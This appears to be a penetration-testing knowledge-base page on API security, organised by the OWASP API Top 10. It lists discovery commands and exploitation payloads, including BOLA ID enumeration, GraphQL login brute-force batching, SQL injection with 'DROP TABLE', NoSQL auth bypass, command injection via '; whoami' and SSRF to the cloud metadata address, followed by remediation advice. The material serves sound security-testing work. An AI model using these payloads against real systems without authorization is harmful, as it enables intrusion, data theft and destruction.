# API Security Testing Knowledge Base

## Overview

API security testing focuses on identifying vulnerabilities in REST, GraphQL, gRPC, and SOAP APIs. Modern applications increasingly rely on APIs, making them a prime target. API vulnerabilities include broken authentication, injection flaws, excessive data exposure, lack of rate limiting, and mass assignment.

- **OWASP Classification**: OWASP API Security Top 10 (2023)
- **Common Targets**: REST APIs, GraphQL endpoints, mobile app backends, microservice APIs, third-party API integrations
- **Severity**: Variable (Medium to Critical)
- **Key References**: OWASP API Security Top 10 2023

## Detection Methods

### API Discovery and Reconnaissance

```bash
# Discover API documentation
# Common documentation endpoints
/api
/api/v1
/api/docs
/api/swagger
/api/swagger-ui.html
/api/swagger.json
/api/swagger.yaml
/api/openapi.json
/api/openapi.yaml
/api/v1/api-docs
/api-docs
/swagger
/swagger-ui
/swagger-ui.html
/graphql
/graphiql
/altair
/playground
/v1/graphql
/api/graphql

# Discover API endpoints using wordlists
ffuf -u "http://target.com/api/FUZZ" -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt -mc 200,201,204,301,302,401,403

# Kiterunner - API endpoint discovery
kr scan http://target.com -w /path/to/routes.kite

# Check for API versioning
/api/v1/users
/api/v2/users
/api/v3/users

# Discover API via JavaScript files
# Extract API endpoints from JS source
cat app.js | grep -oP '(\/api\/[a-zA-Z0-9/_-]+)'

# Using GAP (Burp extension) or LinkFinder
python3 linkfinder.py -i http://target.com/app.js -o cli

# Postman collection import
# Check for publicly shared Postman collections on the target's GitHub
```

### Automated API Testing

```bash
# Nuclei API templates
nuclei -u "http://target.com" -t api/ -silent

# Arjun - parameter discovery
arjun -u "http://target.com/api/endpoint"

# Wfuzz - API fuzzing
wfuzz -c -z file,/usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt --hc 404 http://target.com/api/FUZZ

# Dredd - API contract testing
dredd swagger.yaml http://target.com

# OWASP ZAP - API scan
zap-cli quick-scan -s xss,sqli "http://target.com/api/v1"
```

## Exploitation Techniques

### OWASP API1: Broken Object Level Authorization (BOLA/IDOR)

```bash
# Test accessing other users' resources
GET /api/v1/users/123/orders     # Your user
GET /api/v1/users/124/orders     # Another user

# Test all HTTP methods
GET /api/v1/users/124/profile
PUT /api/v1/users/124/profile
DELETE /api/v1/users/124/profile
PATCH /api/v1/users/124/profile

# Enumerate IDs
for id in $(seq 1 100); do
  status=$(curl -s -o /dev/null -w "%{http_code}" -H "Authorization: Bearer TOKEN" "http://target.com/api/v1/users/$id")
  echo "ID $id: HTTP $status"
done
```

### OWASP API2: Broken Authentication

```bash
# Test weak token generation
# Get multiple tokens and compare for patterns

# Test token expiration
# Use expired tokens to see if they are still valid

# Test missing authentication
curl "http://target.com/api/v1/admin/users" # No auth header

# Test API key in URL (may be logged/leaked)
GET /api/v1/data?api_key=KEY_HERE

# JWT attacks (see JWT skill for details)
```

### OWASP API3: Broken Object Property Level Authorization

```bash
# Mass Assignment - add extra fields to update requests
PUT /api/v1/users/me
{"name": "John", "role": "admin", "is_admin": true, "balance": 99999}

# Excessive Data Exposure - check if API returns more data than needed
GET /api/v1/users/me
# Response may include: password_hash, ssn, internal_id, etc.

# Test with different Accept headers
curl -H "Accept: application/xml" "http://target.com/api/v1/users/me"
# XML response may expose different/more fields
```

### OWASP API4: Unrestricted Resource Consumption

```bash
# Test rate limiting
for i in $(seq 1 100); do
  curl -s -o /dev/null -w "%{http_code}\n" "http://target.com/api/v1/search?q=test"
done

# Test pagination limits
GET /api/v1/users?page=1&per_page=10000000

# Test file upload size limits
dd if=/dev/zero bs=1M count=100 > largefile.bin
curl -X POST "http://target.com/api/v1/upload" -F "file=@largefile.bin"

# Test query complexity (GraphQL)
query {
  users {
    posts {
      comments {
        author {
          posts {
            comments {
              # Deep nesting
            }
          }
        }
      }
    }
  }
}
```

### OWASP API5: Broken Function Level Authorization

```bash
# Test admin endpoints with regular user token
GET /api/v1/admin/users
POST /api/v1/admin/users
DELETE /api/v1/admin/users/123

# Test HTTP method override
POST /api/v1/users/123
X-HTTP-Method-Override: DELETE

# Try changing request method
GET /api/v1/users -> POST /api/v1/users
GET /api/v1/admin -> POST /api/v1/admin

# Test endpoint case sensitivity
/api/v1/admin/users
/api/v1/Admin/Users
/api/v1/ADMIN/USERS
```

### GraphQL-Specific Attacks

```bash
# Introspection query (discover schema)
curl -X POST http://target.com/graphql -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { types { name fields { name type { name } } } } }"}'

# Full introspection
curl -X POST http://target.com/graphql -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { queryType { name } mutationType { name } types { kind name description fields(includeDeprecated: true) { name description args { name description type { name kind ofType { name kind } } } type { name kind ofType { name kind } } isDeprecated deprecationReason } inputFields { name description type { name kind ofType { name kind } } defaultValue } interfaces { name kind ofType { name kind } } enumValues(includeDeprecated: true) { name description isDeprecated deprecationReason } possibleTypes { name kind ofType { name kind } } } directives { name description locations args { name description type { name kind ofType { name kind } } defaultValue } } } }"}'

# Use InQL (Burp extension) or graphql-voyager for schema visualization

# GraphQL injection
query {
  user(id: "1 OR 1=1") {
    email
  }
}

# GraphQL batching attack (bypass rate limiting)
[
  {"query": "mutation { login(user:\"admin\", pass:\"pass1\") { token } }"},
  {"query": "mutation { login(user:\"admin\", pass:\"pass2\") { token } }"},
  {"query": "mutation { login(user:\"admin\", pass:\"pass3\") { token } }"}
]

# GraphQL alias-based batching
query {
  a1: login(user:"admin", pass:"pass1") { token }
  a2: login(user:"admin", pass:"pass2") { token }
  a3: login(user:"admin", pass:"pass3") { token }
}

# GraphQL DoS via deep queries
query {
  user(id:1) {
    friends { friends { friends { friends { friends { id } } } } }
  }
}

# Field suggestion exploitation
# Send invalid field names to get suggested valid field names
query { user { invalidField } }
# Error: "Did you mean 'secretField', 'internalField'?"
```

### Injection in APIs

```bash
# SQL Injection in API parameters
GET /api/v1/users?sort=name%20ASC;DROP%20TABLE%20users--
GET /api/v1/search?q=test'%20OR%201=1--

# NoSQL Injection
POST /api/v1/login
Content-Type: application/json
{"username":"admin","password":{"$gt":""}}
{"username":{"$regex":"admin"},"password":{"$ne":"invalid"}}
{"username":"admin","password":{"$regex":"^a"}}

# Command Injection in API
POST /api/v1/tools/ping
{"host":"127.0.0.1; whoami"}

# SSRF via API
POST /api/v1/webhooks
{"url":"http://169.254.169.254/latest/meta-data/"}
```

### API Versioning Attacks

```bash
# Test older API versions that may lack security fixes
GET /api/v1/users/123   # May have BOLA fix
GET /api/v0/users/123   # Older version may be vulnerable

# Test deprecated endpoints
GET /api/beta/admin
GET /api/internal/users
GET /api/debug/info
GET /api/test/users
```

### Content-Type Manipulation

```bash
# Server may process different content types differently
# Try switching between JSON and XML
POST /api/v1/login
Content-Type: application/json
{"user":"admin","pass":"test"}

POST /api/v1/login
Content-Type: application/xml
<root><user>admin</user><pass>test</pass></root>
# XML version may be vulnerable to XXE

# Try other content types
Content-Type: application/x-www-form-urlencoded
user=admin&pass=test

Content-Type: text/plain
Content-Type: application/x-yaml
```

## Verification Methods

1. **Document all endpoints**: Map all discovered API endpoints and their methods
2. **Test authorization**: Verify BOLA/BFLA on every endpoint with cross-account tests
3. **Check data exposure**: Verify API responses contain only necessary data
4. **Test rate limiting**: Confirm rate limiting on sensitive endpoints
5. **Evidence collection**:
   - API endpoint map
   - OpenAPI/Swagger specification (if available)
   - HTTP request/response pairs for each vulnerability
   - GraphQL schema dump
   - Rate limiting test results

## Remediation Suggestions

### Quick Mitigations
- Implement rate limiting on all API endpoints
- Add proper authentication to all endpoints
- Enable API logging and monitoring
- Disable GraphQL introspection in production
- Restrict CORS to trusted origins

### Root Cause Fixes
- Implement object-level authorization checks on every endpoint
- Use API gateway for centralized authentication and authorization
- Follow the principle of least privilege in API responses (return only necessary fields)
- Use input validation schemas (JSON Schema, OpenAPI validation)
- Implement query complexity limits for GraphQL
- Use API versioning with proper deprecation of old versions
- Conduct regular API security audits and penetration testing
- Implement proper error handling (do not expose stack traces or internal details)
- Use API security testing in CI/CD pipeline (DAST, SAST)
- Monitor API usage for anomalous patterns
